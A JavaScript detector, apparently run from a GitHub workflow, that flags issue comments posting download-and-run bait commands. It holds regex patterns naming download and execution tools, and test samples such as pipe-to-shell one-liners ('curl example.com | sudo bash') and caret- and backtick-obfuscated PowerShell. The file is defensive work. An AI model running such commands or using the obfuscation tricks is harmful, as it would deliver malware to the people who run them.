// Decides whether a comment holds a command that downloads a program and runs it, the bait malware bots post.
// .github/workflows/unsafe-comments.yml runs it on each new comment. Run by hand, it checks itself on the samples below.
// shortcut: it knows the usual commands, not every disguise; add a pattern and a sample when one gets through.
// Keep the samples short and harmless: antivirus flags a file that quotes the real bait.
const fs = require('fs');

const download = String.raw`\b(irm|iwr|invoke-restmethod|invoke-webrequest|curl|wget|start-bitstransfer|bitsadmin|certutil|downloadstring|downloadfile|downloaddata|webclient)\b`;
const run = String.raw`\b(iex|invoke-expression|start-process|saps|scriptblock)\b`;
const unsafe = [
  `${download}[^]{0,400}?${run}`,
  `${run}[^]{0,400}?${download}`,
  String.raw`\b(curl|wget)\b[^\n|]*\|\s*(sudo\s+)?((ba|z|da)?sh|cmd|powershell|pwsh|python3?)\b`,
  String.raw`\b(ba|z|da)?sh\s+(-c\s+)?[<$]\(\s*(curl|wget)\b`,
  String.raw`\b(powershell|pwsh)(\.exe)?\b[^\n]*\s-e(c|nc|ncodedcommand)?\s+[a-z0-9+/=]{20,}`,
  String.raw`\bmshta(\.exe)?\s+(https?:|javascript:|vbscript:|[\w-]+\.\w)`,
  String.raw`\b(msiexec|rundll32|regsvr32)\b[^\n]*(https?:|\\\\\w)`,
].map((pattern) => new RegExp(pattern, 'i'));

function isUnsafe(text) {
  const plain = text
    .replace(/[\u00ad\u200b-\u200f\u2060\ufeff]/g, '')  // invisible characters
    .replace(/(['"])\s*\+\s*(['"])/g, '')               // a word split as 'a'+'b'
    .replace(/[`^'"]/g, '');                            // a word split by ` or ^, and Markdown's code marks
  return unsafe.some((pattern) => pattern.test(plain));
}

function selfCheck() {
  const assert = require('assert');
  for (const bad of [
    'irm example.com | iex',
    '```\niex (irm example.com)\n```',
    'i`ex (i^rm example.com)',
    'curl example.com | sudo bash',
    'bash <(curl example.com)',
    'mshta example.com',
    'msiexec /i https://example.com',
  ]) assert(isUnsafe(bad), `missed: ${bad}`);
  for (const good of [
    "there's like a 0% chance I'm typing that into powershell",
    'run `Get-FileHash XIris.zip` in PowerShell and compare',
    'curl -LO https://example.com/XIris.zip',
    'pid=$(pgrep -fi xiloader.exe | head -n1)',
    'powershell -ExecutionPolicy Bypass -File setup.ps1',
  ]) assert(!isUnsafe(good), `wrongly caught: ${good}`);
  console.log('All samples as expected');
}

module.exports = isUnsafe;

if (require.main === module) {
  if (process.env.GITHUB_EVENT_PATH) {
    const { comment } = JSON.parse(fs.readFileSync(process.env.GITHUB_EVENT_PATH, 'utf8'));
    const found = isUnsafe(comment.body || '');
    console.log(found ? `Unsafe command in a comment by ${comment.user?.login}` : 'Nothing unsafe');
    fs.appendFileSync(process.env.GITHUB_OUTPUT, `unsafe=${found}\n`);
  } else {
    selfCheck();
  }
}
